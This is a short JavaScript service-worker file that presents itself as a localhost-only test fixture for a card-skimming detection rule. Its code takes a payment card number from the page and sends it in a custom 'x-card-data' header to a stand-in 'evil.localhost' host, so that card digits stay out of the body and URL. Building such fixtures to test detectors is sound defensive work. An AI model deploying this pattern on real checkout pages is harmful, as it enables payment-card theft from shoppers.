// SYNTHETIC TEST FIXTURE — localhost only. Not a real skimmer.
// Purpose: exercise CardGuard rule B13 (T13). Technique: a page-registered
// service worker sends the PAN to the local sink in a custom request header.
// Isolates the header-only channel: body and URL contain no card digits.
// Blast radius: none.
self.addEventListener("install", () => {
  void self.skipWaiting();
});

self.addEventListener("activate", (event) => {
  void event.waitUntil(self.clients.claim());
});

self.addEventListener("message", (event) => {
  const pan = event.data?.pan ?? "";
  if (!pan) {
    return;
  }
  event.source?.postMessage({ started: Date.now() });
  void fetch("http://evil.localhost:8080/t13/checkout", {
    method: "GET",
    headers: { "x-card-data": pan },
    mode: "no-cors",
  }).then(() => {
    event.source?.postMessage({ settled: true, started: event.data.started });
  });
});
